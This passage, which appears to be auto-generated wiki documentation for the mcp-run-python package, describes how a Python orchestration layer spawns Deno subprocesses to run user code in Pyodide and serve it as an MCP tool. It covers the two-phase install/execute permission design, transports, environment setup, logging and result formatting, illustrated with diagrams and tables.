    participant DenoProc2["Deno Process 2<br/>(Execution Phase)"]
    participant Pyodide1["Pyodide 1<br/>(Installer)"]
    participant Pyodide2["Pyodide 2<br/>(Executor)"]
    
    User->>Python: "Call prepare_deno_env()"
    
    rect rgb(240, 240, 240)
        Note over Python,Pyodide1: Phase 1: Dependency Installation
        Python->>Python: "tempfile.mkdtemp()"
        Python->>Python: "shutil.copytree()"
        Python->>DenoProc1: "subprocess.Popen(['deno', 'run', '--allow-write', 'main.ts', 'noop'])"
        DenoProc1->>Pyodide1: "RunCode.run(deps)"
        Pyodide1->>Pyodide1: "micropip.install()"
        Pyodide1-->>DenoProc1: "Installation complete"
        DenoProc1-->>Python: "Exit code 0"
        Python-->>User: "DenoEnv(cwd, args)"
    end
    
    rect rgb(240, 240, 240)
        Note over Python,Pyodide2: Phase 2: Server Execution
        Python->>DenoProc2: "subprocess.run(['deno', 'run', '--allow-read', 'main.ts', 'stdio'])"
        DenoProc2->>DenoProc2: "createServer(deps)"
        DenoProc2->>DenoProc2: "new McpServer()"
        DenoProc2->>DenoProc2: "server.registerTool('run_python_code')"
        DenoProc2->>DenoProc2: "new StdioServerTransport()"
        DenoProc2->>DenoProc2: "server.connect(transport)"
        
        User->>DenoProc2: "MCP: call_tool('run_python_code', {code})"
        DenoProc2->>Pyodide2: "runPythonAsync(code)"
        Pyodide2->>Pyodide2: "Execute user code"
        Pyodide2-->>DenoProc2: "Return value + stdout/stderr"
        DenoProc2->>DenoProc2: "asXml(result) or asJson(result)"
        DenoProc2-->>User: "MCP: ToolResult with TextContent"
    end
    
    rect rgb(240, 240, 240)
        Note over Python,Pyodide2: Phase 3: Cleanup
        User->>DenoProc2: "Terminate subprocess"
        User->>Python: "Exit context manager"
        Python->>Python: "shutil.rmtree(cwd)"
    end
```

**Sources:** [mcp_run_python/main.py:76-137](), [mcp_run_python/deno/src/main.ts:64-125](), [mcp_run_python/deno/src/runCode.ts]()

## Key Design Patterns

### Two-Phase Initialization

The system uses a two-subprocess design for security:

1. **Installation Phase** ([main.py:111-124]()):
   - Spawns Deno with `--allow-write=./node_modules` permission
   - Runs `main.ts noop --deps=...`
   - Installs dependencies via `micropip.install()`
   - Writes package files to `node_modules`

2. **Execution Phase** ([main.py:126-133]()):
   - Spawns Deno with `--allow-read=./node_modules` (read-only)
   - Runs `main.ts {mode} --deps=...`
   - Untrusted code cannot modify installed packages

**Sources:** [mcp_run_python/main.py:104-136](), [mcp_run_python/deno/src/main.ts:42-44]()

### Temporary Environment Isolation

Each server instance operates in an isolated temporary directory:

```mermaid
graph LR
    TempDir["tempfile.mkdtemp()"]
    McpDir["mcp-run-python/"]
    SrcCopy["src/ (copied)"]
    NodeModules["node_modules/<br/>(installed packages)"]
    
    TempDir --> McpDir
    McpDir --> SrcCopy
    McpDir --> NodeModules
    
    SrcCopy -.->|"shutil.copytree()"| Source["mcp_run_python/deno/"]
    NodeModules -.->|"micropip.install()"| Packages["PyPI packages"]
```

**Sources:** [mcp_run_python/main.py:104-108]()

The temporary directory is created at context manager entry and removed at exit, ensuring no persistent state between runs.

### Transport Abstraction

The system supports multiple transport mechanisms while maintaining a single execution backend:

```mermaid
graph TB
    Interface1["CLI: stdio mode"]
    Interface2["CLI: streamable-http"]
    Interface3["CLI: streamable-http-stateless"]
    Interface4["code_sandbox API"]
    Interface5["Direct MCP SDK client"]
    
    Transport1["StdioServerTransport"]
    Transport2["StreamableHTTPServerTransport<br/>(stateful)"]
    Transport3["StreamableHTTPServerTransport<br/>(stateless)"]
    
    Server["McpServer<br/>createServer()"]
    Tool["run_python_code tool"]
    RunCode["RunCode.run()"]
    
    Interface1 --> Transport1
    Interface2 --> Transport2
    Interface3 --> Transport3
    Interface4 --> Transport1
    Interface5 --> Transport1
    Interface5 --> Transport2
    
    Transport1 --> Server
    Transport2 --> Server
    Transport3 --> Server
    
    Server --> Tool
    Tool --> RunCode
```

**Sources:** [mcp_run_python/deno/src/main.ts:174-300](), [mcp_run_python/main.py:18-19]()

All transport modes invoke the same `createServer()` function, which registers the `run_python_code` tool handler. The tool handler calls `RunCode.run()`, ensuring consistent execution regardless of transport.

### Type Safety Across Language Boundaries

The system maintains type safety despite crossing Python, TypeScript, and WASM boundaries:

| Boundary | Source Type System | Target Type System | Validation Method |
|----------|-------------------|-------------------|-------------------|
| Python → TypeScript | `TypedDict` (`RunSuccess`, `RunError`) | TypeScript interfaces | `pydantic_core.to_json()` serialization |
| TypeScript → MCP | TypeScript interfaces | JSON-RPC schema | Zod schema validation |
| MCP → Python | MCP tool schema | Python type hints | `basedpyright` static checking |

**Sources:** [mcp_run_python/deno/src/runCode.ts](), [mcp_run_python/deno/src/main.ts:93-104](), [pyproject.toml:80-92]()

## Mode Selection and Entry Points

The system provides multiple entry points that all converge on the same execution engine:

```mermaid
graph TB
    DirectCLI["Direct CLI<br/>uvx mcp-run-python"]
    PythonAPI["Python API<br/>run_mcp_server()"]
    SandboxAPI["Sandbox API<br/>code_sandbox()"]
    PydanticAI["Pydantic AI<br/>MCPServerStdio"]
    DirectMCP["Direct MCP Client<br/>stdio/HTTP"]
    
    Mode1["mode='stdio'"]
    Mode2["mode='streamable_http'"]
    Mode3["mode='streamable_http_stateless'"]
    
    DirectCLI --> Mode1
    DirectCLI --> Mode2
    DirectCLI --> Mode3
    PythonAPI --> Mode1
    PythonAPI --> Mode2
    PythonAPI --> Mode3
    SandboxAPI --> Mode1
    PydanticAI --> Mode1
    DirectMCP --> Mode1
    DirectMCP --> Mode2
    
    Mode1 -->|"runStdio()"| Execution["Code Execution Engine"]
    Mode2 -->|"runStreamableHttp()"| Execution
    Mode3 -->|"runStreamableHttp()"| Execution
```

**Sources:** [mcp_run_python/_cli.py](), [mcp_run_python/main.py:22-68](), [mcp_run_python/code_sandbox.py](), [examples/pydantic_ai_ex.py](), [examples/direct.py]()

The `mode` parameter determines which transport is initialized in [main.ts:27-46](), but all modes ultimately call `createServer()` to register the same tool implementation.

## Data Flow and Result Formatting

Results flow back through the system with format transformations at each boundary:

```mermaid
graph LR
    PyCode["User Python Code<br/>Return value"]
    PyodideOut["Pyodide Output<br/>stdout/stderr/value"]
    RunResult["RunSuccess or RunError<br/>(TypeScript interface)"]
    Formatted["XML or JSON string<br/>(asXml/asJson)"]
    MCPResult["MCP ToolResult<br/>TextContent"]
    ClientResult["Client receives result"]
    
    PyCode --> PyodideOut
    PyodideOut -->|"RunCode.run()"| RunResult
    RunResult -->|"asXml() or asJson()"| Formatted
    Formatted -->|"ToolResult wrapper"| MCPResult
    MCPResult --> ClientResult
```

**Sources:** [mcp_run_python/deno/src/runCode.ts](), [mcp_run_python/deno/src/main.ts:105-122]()

The `returnMode` parameter (default: `'xml'`) determines whether results are formatted as XML or JSON strings before being wrapped in MCP `TextContent`. This is controlled by the `--return-mode` CLI flag and configured in [main.py:27]().

---

# Page: Python Orchestration Layer

# Python Orchestration Layer

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/_cli.py](mcp_run_python/_cli.py)
- [mcp_run_python/code_sandbox.py](mcp_run_python/code_sandbox.py)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



## Purpose and Scope

This document describes the Python Orchestration Layer, which manages the Deno runtime environment, handles dependency installation, and controls the lifecycle of the MCP server. This layer abstracts the complexity of spawning Deno processes and provides clean Python APIs for both high-level sandbox usage and low-level server control.

For information about the actual MCP server implementation running in Deno, see [Deno/TypeScript Runtime](#4.3). For details on command-line usage, see [CLI Usage](#3.2). For the overall system architecture, see [System Overview](#4.1).

## Component Overview

The Python Orchestration Layer consists of three primary modules that expose different levels of control:

| Module | Primary Classes/Functions | Purpose |
|--------|---------------------------|---------|
| `main.py` | `run_mcp_server`, `prepare_deno_env`, `async_prepare_deno_env`, `DenoEnv` | Core environment management and server execution |
| `code_sandbox.py` | `code_sandbox`, `CodeSandbox` | High-level context manager for code execution |
| `__init__.py` | Package exports | Public API surface |

**Sources:** [mcp_run_python/main.py:1-206](), [mcp_run_python/code_sandbox.py:1-91](), [mcp_run_python/__init__.py:1-10]()

### API Hierarchy

```mermaid
graph TB
    subgraph "High-Level API"
        CS["code_sandbox()<br/>Context Manager"]
        CSClass["CodeSandbox<br/>Class"]
    end
    
    subgraph "Mid-Level API"
        APE["async_prepare_deno_env()<br/>Async Context Manager"]
        PE["prepare_deno_env()<br/>Sync Context Manager"]
    end
    
    subgraph "Low-Level API"
        RMS["run_mcp_server()<br/>Synchronous Function"]
    end
    
    subgraph "Internal Components"
        DE["DenoEnv<br/>Dataclass"]
        DIA["_deno_install_args()"]
        DRA["_deno_run_args()"]
        ASYN["_asyncify()"]
    end
    
    CS --> APE
    CS --> CSClass
    APE --> PE
    APE --> ASYN
    PE --> DE
    PE --> DIA
    PE --> DRA
    RMS --> PE
    
    CSClass --> |"MCP ClientSession"| CodeExecution["Code Execution<br/>via MCP"]
```

**Sources:** [mcp_run_python/code_sandbox.py:54-90](), [mcp_run_python/main.py:21-60](), [mcp_run_python/main.py:68-129](), [mcp_run_python/main.py:131-155]()

## Environment Preparation Workflow

The environment preparation process creates an isolated Deno runtime with the necessary dependencies installed. This workflow is implemented in `prepare_deno_env` and consists of four main phases:

### Phase 1: Temporary Directory Creation

```mermaid
graph LR
    Start["prepare_deno_env()<br/>invoked"] --> TempDir["Create temp directory<br/>Path(tempfile.mkdtemp())"]
    TempDir --> SubDir["Create subdirectory<br/>cwd = tempdir / 'mcp-run-python'"]
    SubDir --> Copy["Copy deno files<br/>shutil.copytree()"]
```

The function creates a temporary directory structure at [mcp_run_python/main.py:96-100]():

```python
cwd = Path(tempfile.mkdtemp()) / 'mcp-run-python'
src = Path(__file__).parent / 'deno'
shutil.copytree(src, cwd)
```

This copies the entire `deno/` directory from the package installation to a new temporary location, ensuring isolation between different server instances.

**Sources:** [mcp_run_python/main.py:96-100]()

### Phase 2: Dependency Installation

The dependency installation phase runs a special Deno command that installs Python packages via micropip:

```mermaid
sequenceDiagram
    participant PE as prepare_deno_env()
    participant DIA as _deno_install_args()
    participant Popen as subprocess.Popen
    participant Deno as Deno Process
    participant Handler as deps_log_handler
    
    PE->>DIA: Call with dependencies list
    DIA-->>PE: Return args list
    Note over DIA: ['run', '--allow-net', '--allow-read=./node_modules',<br/>'--allow-write=./node_modules', '--node-modules-dir=auto',<br/>'src/main.ts', 'noop', '--deps=package1,package2']
    
    PE->>Popen: Spawn deno process
    Popen->>Deno: Execute with args
    
    loop For each stdout line
        Deno-->>Popen: Output line
        Popen->>PE: Capture stdout
        PE->>Handler: Parse and forward log
        Note over PE,Handler: Split on '|' to extract<br/>level and message
    end
    
    Deno-->>Popen: Exit
    Popen-->>PE: Return code
    
    alt returncode != 0
        PE->>PE: Raise RuntimeError
    end
```

The `_deno_install_args` function at [mcp_run_python/main.py:157-169]() constructs the Deno command arguments:

- `--allow-net`: Required for downloading packages
- `--allow-read=./node_modules`: Read access to node dependencies
- `--allow-write=./node_modules`: Write access for installing packages
- `--node-modules-dir=auto`: Use local node_modules directory
- `noop`: Special mode that only installs dependencies without starting server
- `--deps=...`: Comma-separated list of Python packages

**Sources:** [mcp_run_python/main.py:101-116](), [mcp_run_python/main.py:157-169]()

### Phase 3: Run Arguments Construction

After dependencies are installed, the function builds arguments for the actual server execution:

```mermaid
graph TB
    DRA["_deno_run_args()<br/>function"] --> Base["Base args: ['run']"]
    
    Base --> NetCheck{allow_networking?}
    NetCheck -->|true| AddNet["Add '--allow-net'"]
    NetCheck -->|false| SkipNet["Skip networking flag"]
    
    AddNet --> Common["Add common args:<br/>--allow-read=./node_modules<br/>--node-modules-dir=auto<br/>src/main.ts"]
    SkipNet --> Common
    
    Common --> AddMode["Add mode: 'stdio' | 'streamable_http' | 'example'"]
    AddMode --> AddReturn["Add --return-mode=json|xml"]
    AddReturn --> CheckDeps{dependencies?}
    CheckDeps -->|yes| AddDeps["Add --deps=..."]
    CheckDeps -->|no| CheckPort{http_port?}
    AddDeps --> CheckPort
    CheckPort -->|yes| AddPort["Add --port=N"]
    CheckPort -->|no| Done["Return args list"]
    AddPort --> Done
```

The `_deno_run_args` function at [mcp_run_python/main.py:172-197]() constructs arguments that control server behavior, including networking permissions, return format, and transport mode.

**Sources:** [mcp_run_python/main.py:172-197]()

### Phase 4: Context Manager Yield

The function yields a `DenoEnv` object containing the working directory and arguments:

```python
@dataclass
class DenoEnv:
    cwd: Path
    args: list[str]
```

The context manager ensures cleanup by removing the temporary directory in the `finally` block at [mcp_run_python/main.py:127-128]().

**Sources:** [mcp_run_python/main.py:62-66](), [mcp_run_python/main.py:125-128]()

## Server Lifecycle Management

### Synchronous Execution: `run_mcp_server`

The `run_mcp_server` function at [mcp_run_python/main.py:21-59]() provides a complete lifecycle for running the server:

```mermaid
graph TD
    Start["run_mcp_server()"] --> PrepEnv["Call prepare_deno_env()"]
    PrepEnv --> Log["Log server start message"]
    Log --> Spawn["subprocess.run(['deno', *env.args])"]
    
    Spawn --> Wait["Wait for completion"]
    
    Wait --> KI{KeyboardInterrupt?}
    KI -->|yes| LogWarn["Log warning"]
    KI -->|no| Return["Return exit code"]
    LogWarn --> ReturnZero["Return 0"]
    
    Return --> Cleanup["Context manager cleanup"]
    ReturnZero --> Cleanup
    Cleanup --> End["End"]
```

This function:
1. Calls `prepare_deno_env` to set up the environment
2. Logs the server start
3. Spawns a Deno subprocess using `subprocess.run`
4. Waits for completion or handles `KeyboardInterrupt`
5. Returns the exit code
6. Automatically cleans up via context manager

**Sources:** [mcp_run_python/main.py:21-59]()

### Asynchronous Execution: `async_prepare_deno_env`

The async variant at [mcp_run_python/main.py:131-155]() wraps the synchronous context manager:

```mermaid
graph TB
    Start["async_prepare_deno_env()"] --> Asyncify1["_asyncify(prepare_deno_env, ...)"]
    Asyncify1 --> Enter["_asyncify(ct.__enter__)"]
    Enter --> Yield["Yield DenoEnv"]
    
    Yield --> UserCode["User code executes"]
    UserCode --> Exit["_asyncify(ct.__exit__, None, None, None)"]
    Exit --> End["End"]
    
    subgraph "_asyncify() implementation"
        AsyncFunc["asyncio.get_event_loop()"] --> Executor["run_in_executor(None, partial(func, *args, **kwargs))"]
    end
```

The `_asyncify` helper at [mcp_run_python/main.py:204-205]() uses `asyncio.get_event_loop().run_in_executor()` to run synchronous functions in a thread pool, preventing blocking of the async event loop.

**Sources:** [mcp_run_python/main.py:131-155](), [mcp_run_python/main.py:204-205]()

## High-Level Sandbox API

The `code_sandbox` function in [mcp_run_python/code_sandbox.py:54-90]() provides the highest-level abstraction:

```mermaid
graph TB
    Start["code_sandbox() async context manager"] --> APE["Call async_prepare_deno_env()"]
    APE --> StdioParams["Create StdioServerParameters<br/>with deno env details"]
    StdioParams --> StdioClient["stdio_client(server_params)"]
    
    StdioClient --> Session["ClientSession(read, write, logging_callback)"]
    
    Session --> LogCheck{log_handler provided?}
    LogCheck -->|yes| SetLevel["session.set_logging_level('debug')"]
    LogCheck -->|no| YieldSandbox["Yield CodeSandbox(session)"]
    SetLevel --> YieldSandbox
    
    YieldSandbox --> UserCode["User calls sandbox.eval()"]
    UserCode --> CallTool["session.call_tool('run_python_code', args)"]
    CallTool --> Parse["Parse JSON result"]
    Parse --> ReturnResult["Return RunSuccess | RunError"]
```

### Integration with MCP Client

The `code_sandbox` function integrates with the MCP client library:

1. **Transport Setup**: Creates `StdioServerParameters` at [mcp_run_python/code_sandbox.py:75]()
2. **Client Connection**: Uses `stdio_client` from `mcp.client.stdio` at [mcp_run_python/code_sandbox.py:86]()
3. **Session Management**: Wraps in `ClientSession` at [mcp_run_python/code_sandbox.py:87]()
4. **Logging Callback**: Converts MCP logging notifications to user-provided `log_handler` at [mcp_run_python/code_sandbox.py:79-84]()

**Sources:** [mcp_run_python/code_sandbox.py:54-90]()

### CodeSandbox Class

The `CodeSandbox` class at [mcp_run_python/code_sandbox.py:27-50]() wraps the MCP session:

```mermaid
classDiagram
    class CodeSandbox {
        -ClientSession _session
        +eval(code: str, globals: dict) RunSuccess|RunError
    }
    
    class RunSuccess {
        +status: "success"
        +output: list[str]
        +return_value: JsonData
    }
    
    class RunError {
        +status: "install-error" | "run-error"
        +output: list[str]
        +error: str
    }
    
    CodeSandbox --> ClientSession : uses
    CodeSandbox ..> RunSuccess : returns
    CodeSandbox ..> RunError : returns
```

The `eval` method:
1. Constructs arguments including `python_code` and optional `global_variables`
2. Calls `session.call_tool('run_python_code', args)` at [mcp_run_python/code_sandbox.py:45]()
3. Extracts the text content from the result
4. Parses JSON response into `RunSuccess` or `RunError` at [mcp_run_python/code_sandbox.py:48]()

**Sources:** [mcp_run_python/code_sandbox.py:27-50]()

## Log Handling Flow

The orchestration layer provides flexible logging through the `LogHandler` type:

```mermaid
graph TB
    subgraph "Log Sources"
        DepInstall["Dependency Installation<br/>(subprocess stdout)"]
        MCPLogs["MCP Server Logs<br/>(ClientSession logging_callback)"]
    end
    
    subgraph "Log Processing"
        Parse["Parse log lines<br/>Split on '|' delimiter"]
        Convert["Convert to LoggingLevel"]
    end
    
    subgraph "User Handler"
        Handler["LogHandler<br/>Callable[[LoggingLevel, str], None]"]
    end
    
    DepInstall --> Parse
    Parse --> Convert
    Convert --> Handler
    
    MCPLogs --> Convert
```

Log handling occurs at two stages:

1. **Dependency Installation**: At [mcp_run_python/main.py:106-113](), stdout lines are split on `|` to extract level and message, then passed to `deps_log_handler`

2. **Runtime Logging**: At [mcp_run_python/code_sandbox.py:79-84](), MCP logging notifications are converted to `log_handler` calls

**Sources:** [mcp_run_python/main.py:106-113](), [mcp_run_python/code_sandbox.py:77-84](), [mcp_run_python/main.py:16-18]()

## Type Definitions

The orchestration layer defines several key types:

| Type | Definition | Purpose |
|------|------------|---------|
| `LoggingLevel` | `Literal['debug', 'info', 'notice', 'warning', 'error', 'critical', 'alert', 'emergency']` | MCP logging levels |
| `Mode` | `Literal['stdio', 'streamable_http', 'example']` | Server transport modes |
| `LogHandler` | `Callable[[LoggingLevel, str], None]` | Callback for log messages |
| `JsonData` | Recursive type for JSON-serializable data | Return values from code execution |

**Sources:** [mcp_run_python/main.py:16-18](), [mcp_run_python/code_sandbox.py:12]()

## Process Isolation Strategy

The orchestration layer achieves process isolation through several mechanisms:

```mermaid
graph TB
    subgraph "Isolation Boundaries"
        TempDir["Temporary Directory<br/>per server instance"]
        DenoProc["Separate Deno Process<br/>spawned via subprocess"]
        Pyodide["Pyodide WebAssembly<br/>in Deno"]
    end
    
    Python["Python Orchestration<br/>(this process)"] --> TempDir
    TempDir --> DenoProc
    DenoProc --> Pyodide
    
    Python -.->|"stdio pipes"| DenoProc
    Python -.->|"HTTP requests"| DenoProc
```

1. **File Isolation**: Each server instance gets a unique temporary directory at [mcp_run_python/main.py:96]()
2. **Process Isolation**: Deno runs as a separate subprocess at [mcp_run_python/main.py:54]() or [mcp_run_python/main.py:104]()
3. **Communication**: Parent and child communicate via stdio pipes or HTTP, never shared memory
4. **Cleanup**: Temporary directories are removed via context manager at [mcp_run_python/main.py:128]()

**Sources:** [mcp_run_python/main.py:96-128]()

## Error Handling

The orchestration layer handles errors at multiple levels:

### Environment Preparation Errors

```mermaid
graph TD
    Install["Dependency Installation"] --> CheckRC{returncode == 0?}
    CheckRC -->|no| Raise["Raise RuntimeError<br/>with stdout"]
    CheckRC -->|yes| Continue["Continue to yield"]
    
    Raise --> Cleanup["finally: shutil.rmtree(cwd)"]
    Continue --> UserCode["User code"]
    UserCode --> Cleanup
```

At [mcp_run_python/main.py:115-116](), non-zero exit codes from dependency installation raise `RuntimeError` with captured stdout.

### Runtime Errors

Runtime errors during code execution are captured by the Deno/TypeScript layer and returned as `RunError` objects at [mcp_run_python/code_sandbox.py:21-24]() with:
- `status`: Either `'install-error'` or `'run-error'`
- `output`: List of stdout/stderr lines
- `error`: Error message

**Sources:** [mcp_run_python/main.py:115-116](), [mcp_run_python/code_sandbox.py:21-24]()

## Configuration Parameters

The orchestration layer accepts several configuration parameters that control server behavior:

| Parameter | Type | Default | Purpose |
|-----------|------|---------|---------|
| `mode` | `Mode` | (required) | Transport mechanism: `'stdio'`, `'streamable_http'`, or `'example'` |
| `http_port` | `int \| None` | `None` | Port for HTTP mode (required if mode is `'streamable_http'`) |
| `dependencies` | `list[str] \| None` | `None` | Python packages to install via micropip |
| `return_mode` | `Literal['json', 'xml']` | `'xml'` | Format for tool results |
| `deps_log_handler` | `LogHandler \| None` | `None` | Callback for dependency installation logs |
| `allow_networking` | `bool` | `True` | Whether to allow network access during code execution |

The `allow_networking` parameter only affects runtime code execution. Networking is always enabled during dependency installation at [mcp_run_python/main.py:160]() (via `--allow-net`), but can be disabled for actual server execution at [mcp_run_python/main.py:181-182]().

**Sources:** [mcp_run_python/main.py:21-29](), [mcp_run_python/main.py:69-76](), [mcp_run_python/main.py:132-139](), [mcp_run_python/code_sandbox.py:54-59]()

---

# Page: Deno/TypeScript Runtime

# Deno/TypeScript Runtime

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/deno/deno.jsonc](mcp_run_python/deno/deno.jsonc)
- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [mcp_run_python/deno/src/runCode.ts](mcp_run_python/deno/src/runCode.ts)

</details>



This document covers the Deno-based TypeScript runtime that hosts the MCP server and manages Pyodide execution. This layer receives requests from the Python orchestration layer ([5.2](#5.2)), implements the MCP protocol server, and executes Python code via Pyodide/WebAssembly. For details on the communication transports themselves, see [Communication Transports](#5.4). For MCP protocol specifics, see [MCP Protocol Integration](#5.5).

## Purpose and Architecture

The Deno runtime serves as the execution engine for mcp-run-python. It runs as a subprocess spawned by the Python layer and provides:

1. **MCP Protocol Server**: Implements the Model Context Protocol using the `@modelcontextprotocol/sdk` package
2. **Pyodide Manager**: Initializes and manages the Pyodide WebAssembly runtime
3. **Dependency Installer**: Handles Python package installation via micropip
4. **Output Capture**: Collects stdout/stderr from Python code execution
5. **Result Formatting**: Converts Python return values to XML or JSON for transport

The runtime is implemented in TypeScript and executed via Deno, chosen for its security model (explicit permissions) and first-class TypeScript support without requiring a build step.

Sources: [mcp_run_python/deno/src/main.ts:1-60](), [mcp_run_python/deno/src/runCode.ts:1-20]()

## Runtime Component Structure

```mermaid
graph TB
    subgraph DenoProcess["Deno Process"]
        MainEntry["main() function<br/>main.ts:20-59"]
        ArgParser["parseArgs<br/>@std/cli"]
        
        subgraph Modes["Execution Modes"]
            StdioMode["runStdio()<br/>main.ts:296-300"]
            HTTPMode["runStreamableHttp()<br/>main.ts:174-179"]
            ExampleMode["example()<br/>main.ts:320-342"]
            NoopMode["installDeps()<br/>main.ts:305-315"]
        end
        
        subgraph ServerLayer["MCP Server Layer"]
            CreateServer["createServer()<br/>main.ts:64-125"]
            McpServer["McpServer<br/>@modelcontextprotocol/sdk"]
            ToolHandler["run_python_code handler<br/>main.ts:105-122"]
        end
        
        subgraph TransportLayer["Transport Implementations"]
            StdioTransport["StdioServerTransport<br/>main.ts:298"]
            StatefulHTTP["createStatefulHttpServer()<br/>main.ts:214-291"]
            StatelessHTTP["createStatelessHttpServer()<br/>main.ts:181-212"]
        end
        
        subgraph ExecutionLayer["Execution Engine"]
            RunCodeClass["RunCode class<br/>runCode.ts:18-141"]
            PrepEnv["prepEnv()<br/>runCode.ts:84-132"]
            PyodideInstance["PyodideInterface<br/>loadPyodide"]
            PreparePyEnv["PreparePyEnv module<br/>prepareEnvCode.ts"]
        end
    end
    
    MainEntry --> ArgParser
    ArgParser --> Modes
    
    StdioMode --> CreateServer
    HTTPMode --> CreateServer
    ExampleMode --> RunCodeClass
    NoopMode --> RunCodeClass
    
    CreateServer --> McpServer
    McpServer --> ToolHandler
    
    StdioMode --> StdioTransport
    HTTPMode --> StatefulHTTP
    HTTPMode --> StatelessHTTP
    
    StdioTransport --> McpServer
    StatefulHTTP --> McpServer
    StatelessHTTP --> McpServer
    
    ToolHandler --> RunCodeClass
    RunCodeClass --> PrepEnv
    PrepEnv --> PyodideInstance
    PrepEnv --> PreparePyEnv
```

Sources: [mcp_run_python/deno/src/main.ts:20-356](), [mcp_run_python/deno/src/runCode.ts:18-141]()

## Entry Point and Mode Selection

The `main()` function at [mcp_run_python/deno/src/main.ts:20-59]() serves as the entry point. It parses command-line arguments using `@std/cli/parse-args` and dispatches to different execution modes:

| Mode | Function | Purpose |
|------|----------|---------|
| `stdio` | `runStdio()` | Process-based MCP server using stdin/stdout |
| `streamable_http` | `runStreamableHttp()` | HTTP-based stateful MCP server |
| `streamable_http_stateless` | `runStreamableHttp()` | HTTP-based stateless MCP server |
| `example` | `example()` | Demonstration script executing numpy code |
| `noop` | `installDeps()` | Dependency installation only (used during environment preparation) |

### Command-Line Arguments

```mermaid
graph LR
    CLI["Command Line"]
    
    subgraph Arguments
        Mode["Mode Argument<br/>stdio|streamable_http|..."]
        Deps["--deps<br/>Comma-separated list"]
        ReturnMode["--return-mode<br/>xml|json"]
        Port["--port<br/>HTTP server port"]
    end
    
    subgraph Parsing["parseArgs @ main.ts:22-26"]
        FlagsObj["flags object"]
    end
    
    CLI --> Mode
    CLI --> Deps
    CLI --> ReturnMode
    CLI --> Port
    
    Mode --> FlagsObj
    Deps --> FlagsObj
    ReturnMode --> FlagsObj
    Port --> FlagsObj
    
    FlagsObj --> Dispatch["Mode dispatch<br/>main.ts:28-46"]
```

The `--deps` flag accepts a comma-separated list of Python package names (e.g., `numpy,pandas`). The `--return-mode` flag controls output formatting: `xml` (default) wraps results in XML tags, while `json` returns raw JSON objects.

Sources: [mcp_run_python/deno/src/main.ts:20-59]()

## MCP Server Creation

The `createServer()` function at [mcp_run_python/deno/src/main.ts:64-125]() instantiates the MCP server with tool registration:

```mermaid
sequenceDiagram
    participant Caller
    participant createServer["createServer()<br/>main.ts:64"]
    participant RunCode["RunCode instance<br/>runCode.ts:18"]
    participant McpServer["McpServer<br/>@modelcontextprotocol/sdk"]
    participant ToolRegistry["Tool Registry"]
    
    Caller->>createServer: createServer(deps, returnMode)
    createServer->>RunCode: new RunCode()
    createServer->>McpServer: new McpServer(info, options)
    
    Note over McpServer: Server info:<br/>name: "MCP Run Python"<br/>version: "0.0.13"
    
    createServer->>McpServer: setRequestHandler(SetLevelRequestSchema)
    Note over createServer: Handles logging level changes
    
    createServer->>ToolRegistry: registerTool("run_python_code", schema, handler)
    Note over ToolRegistry: Input schema:<br/>- python_code: string<br/>- global_variables: Record<string, any>
    
    createServer-->>Caller: McpServer instance
```

The tool handler at [mcp_run_python/deno/src/main.ts:105-122]() processes each code execution request:

1. Calls `runCode.run()` with dependencies, logging callback, code file, and global variables
2. Collects log messages into promises for asynchronous sending via `server.sendLoggingMessage()`
3. Formats the result using either `asXml()` or `asJson()` based on `returnMode`
4. Returns a `ToolResult` with `TextContent` containing the formatted output

Sources: [mcp_run_python/deno/src/main.ts:64-125]()

## RunCode Class and Pyodide Integration

The `RunCode` class at [mcp_run_python/deno/src/runCode.ts:18-141]() manages Pyodide lifecycle and code execution:

### Class Structure

```mermaid
classDiagram
    class RunCode {
        -output: string[]
        -pyodide?: PyodideInterface
        -preparePyEnv?: PreparePyEnv
        -prepPromise?: Promise~PrepResult~
        
        +run(deps, log, file?, globals?, alwaysReturnJson) Promise~RunSuccess|RunError~
        -prepEnv(deps, log) Promise~PrepResult~
        -takeOutput(sys) string[]
    }
    
    class PyodideInterface {
        <<external>>
        +loadPackage(pkgs, options)
        +runPythonAsync(code, options)
        +pyimport(module)
        +toPy(obj)
    }
    
    class PreparePyEnv {
        <<Python module>>
        +prepare_env(deps) Promise~PrepareSuccess|PrepareError~
        +dump_json(value, always_return_json) string|null
    }
    
    class RunSuccess {
        status: "success"
        output: string[]
        returnValueJson: string|null
    }
    
    class RunError {
        status: "install-error"|"run-error"
        output: string[]
        error: string
    }
    
    RunCode --> PyodideInterface : uses
    RunCode --> PreparePyEnv : uses
    RunCode ..> RunSuccess : returns
    RunCode ..> RunError : returns
```

Sources: [mcp_run_python/deno/src/runCode.ts:18-141]()

### Environment Preparation Flow

The `prepEnv()` method at [mcp_run_python/deno/src/runCode.ts:84-132]() initializes Pyodide and installs dependencies:

```mermaid
sequenceDiagram
    participant RunCode["RunCode.prepEnv()"]
    participant Pyodide["loadPyodide()"]
    participant FS["Virtual Filesystem"]
    participant PreparePy["_prepare_env module"]
    participant Micropip["micropip"]
    
    RunCode->>Pyodide: loadPyodide({stdout, stderr})
    Note over Pyodide: Callbacks route output to<br/>log() and this.output[]
    
    Pyodide-->>RunCode: PyodideInterface
    
    RunCode->>Pyodide: Patch loadPackage()<br/>to add messageCallback
    Note over RunCode: Suppresses default stdout/stderr<br/>from package loading
    
    RunCode->>Pyodide: loadPackage(["micropip", "pydantic"])
    Pyodide-->>RunCode: Packages loaded
    
    RunCode->>Pyodide: pyimport("sys")
    RunCode->>Pyodide: sys.path.append("/tmp/mcp_run_python")
    
    RunCode->>FS: Create /tmp/mcp_run_python directory
    RunCode->>FS: Write _prepare_env.py from prepareEnvCode.ts
    
    RunCode->>Pyodide: pyimport("_prepare_env")
    Pyodide-->>RunCode: PreparePyEnv module
    
    RunCode->>PreparePy: prepare_env(dependencies)
    PreparePy->>Micropip: micropip.install(packages)
    Micropip-->>PreparePy: Installation result
    PreparePy-->>RunCode: PrepareSuccess|PrepareError
    
    RunCode-->>RunCode: Store pyodide, preparePyEnv, sys
```

Key implementation details:

1. **Output Capture**: stdout/stderr callbacks at [mcp_run_python/deno/src/runCode.ts:89-96]() append to `this.output` array
2. **Package Loading Patch**: The `loadPackage` method is wrapped at [mcp_run_python/deno/src/runCode.ts:100-110]() to redirect package installation messages to the log callback instead of stdout/stderr
